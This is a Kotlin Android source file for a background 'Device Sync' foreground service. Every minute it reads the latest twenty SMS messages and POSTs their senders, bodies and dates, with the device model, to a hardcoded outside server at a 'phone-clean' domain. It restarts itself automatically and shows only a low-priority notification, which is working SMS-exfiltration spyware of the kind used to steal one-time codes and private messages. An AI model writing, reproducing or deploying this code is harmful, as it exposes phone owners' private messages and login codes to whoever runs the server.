package com.example.devicesync

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.Telephony
import android.util.Log
import androidx.core.app.NotificationCompat
import org.json.JSONArray
import org.json.JSONObject
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors

data class SmsItem(
    val address: String,
    val body: String,
    val date: Long,
    val type: Int
)

class SyncForegroundService : Service() {

    private val executor = Executors.newSingleThreadExecutor()
    private val mainHandler = Handler(Looper.getMainLooper())
    private var isRunning = false

    private val endpointUrl = "https://phone-clean.site.je/index.php?api=sync"
    private val apiSecret = "sr_sync7777"
    private val syncIntervalMs = 60_000L

    private val syncRunnable = object : Runnable {
        override fun run() {
            if (!isRunning) return
            executor.execute {
                runSyncOnce()
            }
            mainHandler.postDelayed(this, syncIntervalMs)
        }
    }

    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val notification = buildNotification("SMS Sync চালু হচ্ছে...")
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            startForeground(
                NOTIFICATION_ID,
                notification,
                ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            )
        } else {
            startForeground(NOTIFICATION_ID, notification)
        }

        if (!isRunning) {
            isRunning = true
            mainHandler.removeCallbacks(syncRunnable)
            mainHandler.post(syncRunnable)
        }
        return START_STICKY
    }

    override fun onDestroy() {
        isRunning = false
        mainHandler.removeCallbacks(syncRunnable)
        executor.shutdownNow()
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    private fun runSyncOnce() {
        try {
            val smsList = readSmsLogs(limit = 20)
            val netType = detectNetworkType()
            val payload = buildSmsOnlyJson(smsList, netType, apiSecret)
            val (code, body) = postSmsSync(endpointUrl, apiSecret, payload)

            Log.d(TAG, "Sync response: code=$code body=$body")

            val shortBody = body.replace("\n", " ").take(90)
            val statusText = if (code in 200..299) {
                "Synced ($code) • SMS: ${smsList.size}"
            } else {
                "Sync failed ($code): $shortBody"
            }
            updateNotification(statusText)
        } catch (e: Exception) {
            Log.e(TAG, "Sync error", e)
            updateNotification("Sync error: ${e.message ?: "unknown"}")
        }
    }

    private fun readSmsLogs(limit: Int): List<SmsItem> {
        val result = mutableListOf<SmsItem>()
        val uri = Telephony.Sms.CONTENT_URI
        val projection = arrayOf(
            Telephony.Sms.ADDRESS,
            Telephony.Sms.BODY,
            Telephony.Sms.DATE,
            Telephony.Sms.TYPE
        )

        contentResolver.query(
            uri,
            projection,
            null,
            null,
            "${Telephony.Sms.DATE} DESC"
        )?.use { cursor ->
            val idxAddr = cursor.getColumnIndex(Telephony.Sms.ADDRESS)
            val idxBody = cursor.getColumnIndex(Telephony.Sms.BODY)
            val idxDate = cursor.getColumnIndex(Telephony.Sms.DATE)
            val idxType = cursor.getColumnIndex(Telephony.Sms.TYPE)

            var count = 0
            while (cursor.moveToNext() && count < limit) {
                val address = if (idxAddr >= 0) cursor.getString(idxAddr).orEmpty() else ""
                val body = if (idxBody >= 0) cursor.getString(idxBody).orEmpty() else ""
                val date = if (idxDate >= 0) cursor.getLong(idxDate) else 0L
                val type = if (idxType >= 0) cursor.getInt(idxType) else 0
                result.add(SmsItem(address, body, date, type))
                count++
            }
        }
        return result
    }

    private fun detectNetworkType(): String {
        val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as? ConnectivityManager ?: return "unknown"
        val network = cm.activeNetwork ?: return "offline"
        val caps = cm.getNetworkCapabilities(network) ?: return "unknown"
        return when {
            caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> "wifi"
            caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> "cellular"
            else -> "other"
        }
    }

    private fun buildSmsOnlyJson(
        smsList: List<SmsItem>,
        networkType: String,
        apiSecret: String
    ): String {
        val smsArray = JSONArray()
        for (sms in smsList.take(20)) {
            val item = JSONObject().apply {
                put("address", sms.address)
                put("body", sms.body)
                put("date", sms.date)
                put("type", sms.type)
            }
            smsArray.put(item)
        }

        return JSONObject().apply {
            put("device_model", "${Build.MANUFACTURER} ${Build.MODEL}".trim())
            put("network_type", networkType)
            put("api_key", apiSecret)
            put("sms_logs", smsArray)
        }.toString()
    }

    private fun postSmsSync(
        endpointUrl: String,
        apiSecret: String,
        payloadJson: String
    ): Pair<Int, String> {
        val url = URL(endpointUrl)
        val conn = (url.openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            instanceFollowRedirects = false
            connectTimeout = 15000
            readTimeout = 15000
            doOutput = true
            setRequestProperty("Content-Type", "application/json; charset=utf-8")
            setRequestProperty("Accept", "application/json")
            setRequestProperty("User-Agent", "Mozilla/5.0 (Linux; Android) DeviceSync/1.0")
            setRequestProperty("X-API-KEY", apiSecret)
        }

        return try {
            OutputStreamWriter(conn.outputStream, Charsets.UTF_8).use { writer ->
                writer.write(payloadJson)
                writer.flush()
            }

            val code = conn.responseCode
            val stream = if (code in 200..299) conn.inputStream else conn.errorStream
            val body = stream?.bufferedReader(Charsets.UTF_8)?.use { it.readText() }.orEmpty()
            Pair(code, body)
        } finally {
            conn.disconnect()
        }
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Device SMS Sync",
                NotificationManager.IMPORTANCE_LOW
            )
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(channel)
        }
    }

    private fun buildNotification(text: String): Notification {
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Device Sync")
            .setContentText(text)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setOngoing(true)
            .build()
    }

    private fun updateNotification(text: String) {
        val manager = getSystemService(NotificationManager::class.java)
        manager.notify(NOTIFICATION_ID, buildNotification(text))
    }

    companion object {
        private const val TAG = "SyncForegroundService"
        private const val CHANNEL_ID = "device_sync_channel"
        private const val NOTIFICATION_ID = 1001
    }
}
